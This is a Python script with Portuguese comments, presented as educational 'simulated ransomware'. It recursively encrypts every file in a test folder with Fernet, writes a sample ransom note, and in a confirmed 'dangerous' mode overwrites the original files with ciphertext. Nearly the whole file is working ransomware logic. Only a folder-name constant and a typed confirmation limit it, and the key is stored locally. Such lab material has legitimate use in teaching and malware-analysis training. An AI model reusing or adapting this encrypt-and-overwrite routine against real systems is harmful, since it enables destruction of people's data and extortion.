"""
encrypt_simulado.py
Versão educativa e segura:
- Por padrão roda em --simulate e não sobrescreve arquivos originais.
- Cria cópias criptografadas em test_files/encrypted/
- Requer confirmação explícita para modo perigoso (--confirm-unsafe)
"""

import os
import argparse
from cryptography.fernet import Fernet

TEST_DIR = "test_files"
ENCRYPTED_DIR = os.path.join(TEST_DIR, "encrypted")
KEY_FILE = "chave.key"

def gerar_chave():
    chave = Fernet.generate_key()
    with open(KEY_FILE, "wb") as f:
        f.write(chave)
    return chave

def carregar_chave():
    return open(KEY_FILE, "rb").read()

def criptografar_dados(dados, chave):
    f = Fernet(chave)
    return f.encrypt(dados)

def listar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            # evita criptografar arquivos dentro da pasta encrypted e o próprio keyfile
            if ENCRYPTED_DIR in caminho or nome == os.path.basename(KEY_FILE):
                continue
            lista.append(caminho)
    return lista

def modo_simulado(chave, arquivos):
    os.makedirs(ENCRYPTED_DIR, exist_ok=True)
    for caminho in arquivos:
        with open(caminho, "rb") as f:
            dados = f.read()
        dados_enc = criptografar_dados(dados, chave)
        nome_rel = os.path.relpath(caminho, TEST_DIR)
        destino = os.path.join(ENCRYPTED_DIR, nome_rel + ".enc")
        os.makedirs(os.path.dirname(destino), exist_ok=True)
        with open(destino, "wb") as f:
            f.write(dados_enc)
    with open("LEIA_ISSO_EXEMPLO.TXT", "w", encoding="utf-8") as f:
        f.write("Exemplo de nota de resgate (apenas para simulação). Não envie nada a ninguém.\n")
    print(f"[SIMULAÇÃO] Arquivos criptografados (cópias) em: {ENCRYPTED_DIR}")

def modo_perigoso(chave, arquivos):
    # sobrescreve arquivos originais (perigoso)
    for caminho in arquivos:
        with open(caminho, "rb") as f:
            dados = f.read()
        dados_enc = criptografar_dados(dados, chave)
        with open(caminho, "wb") as f:
            f.write(dados_enc)
    with open("LEIA_ISSO_EXEMPLO.TXT", "w", encoding="utf-8") as f:
        f.write("Exemplo de nota de resgate (uso educativo).")
    print("[PERIGOSO] Arquivos originais sobrescritos.")

def main():
    parser = argparse.ArgumentParser(description="Ransomware simulado (educacional).")
    parser.add_argument("--simulate", action="store_true", help="Modo seguro: não sobrescreve arquivos originais.")
    parser.add_argument("--confirm-unsafe", action="store_true", help="Executa o modo perigoso (sobrescreve arquivos) - só em VM.")
    args = parser.parse_args()

    if not os.path.isdir(TEST_DIR):
        print(f"Pasta de teste '{TEST_DIR}' não encontrada. Crie-a e adicione arquivos de exemplo.")
        return

    if not os.path.exists(KEY_FILE):
        chave = gerar_chave()
        print("Chave gerada e salva em chave.key")
    else:
        chave = carregar_chave()
        print("Chave existente carregada.")

    arquivos = listar_arquivos(TEST_DIR)
    if not arquivos:
        print("Nenhum arquivo para criptografar encontrado em", TEST_DIR)
        return

    print("Arquivos encontrados:", len(arquivos))

    if args.simulate:
        modo_simulado(chave, arquivos)
    elif args.confirm_unsafe:
        # confirmação extra
        confirm = input("CONFIRMA executar modo perigoso e sobrescrever arquivos? DIGITE 'CONFIRM' PARA PROSSEGUIR: ")
        if confirm == "CONFIRM":
            modo_perigoso(chave, arquivos)
        else:
            print("Operação abortada.")
    else:
        print("Nenhum modo especificado. Use --simulate (recomendado) ou --confirm-unsafe (perigoso).")

if __name__ == "__main__":
    main()
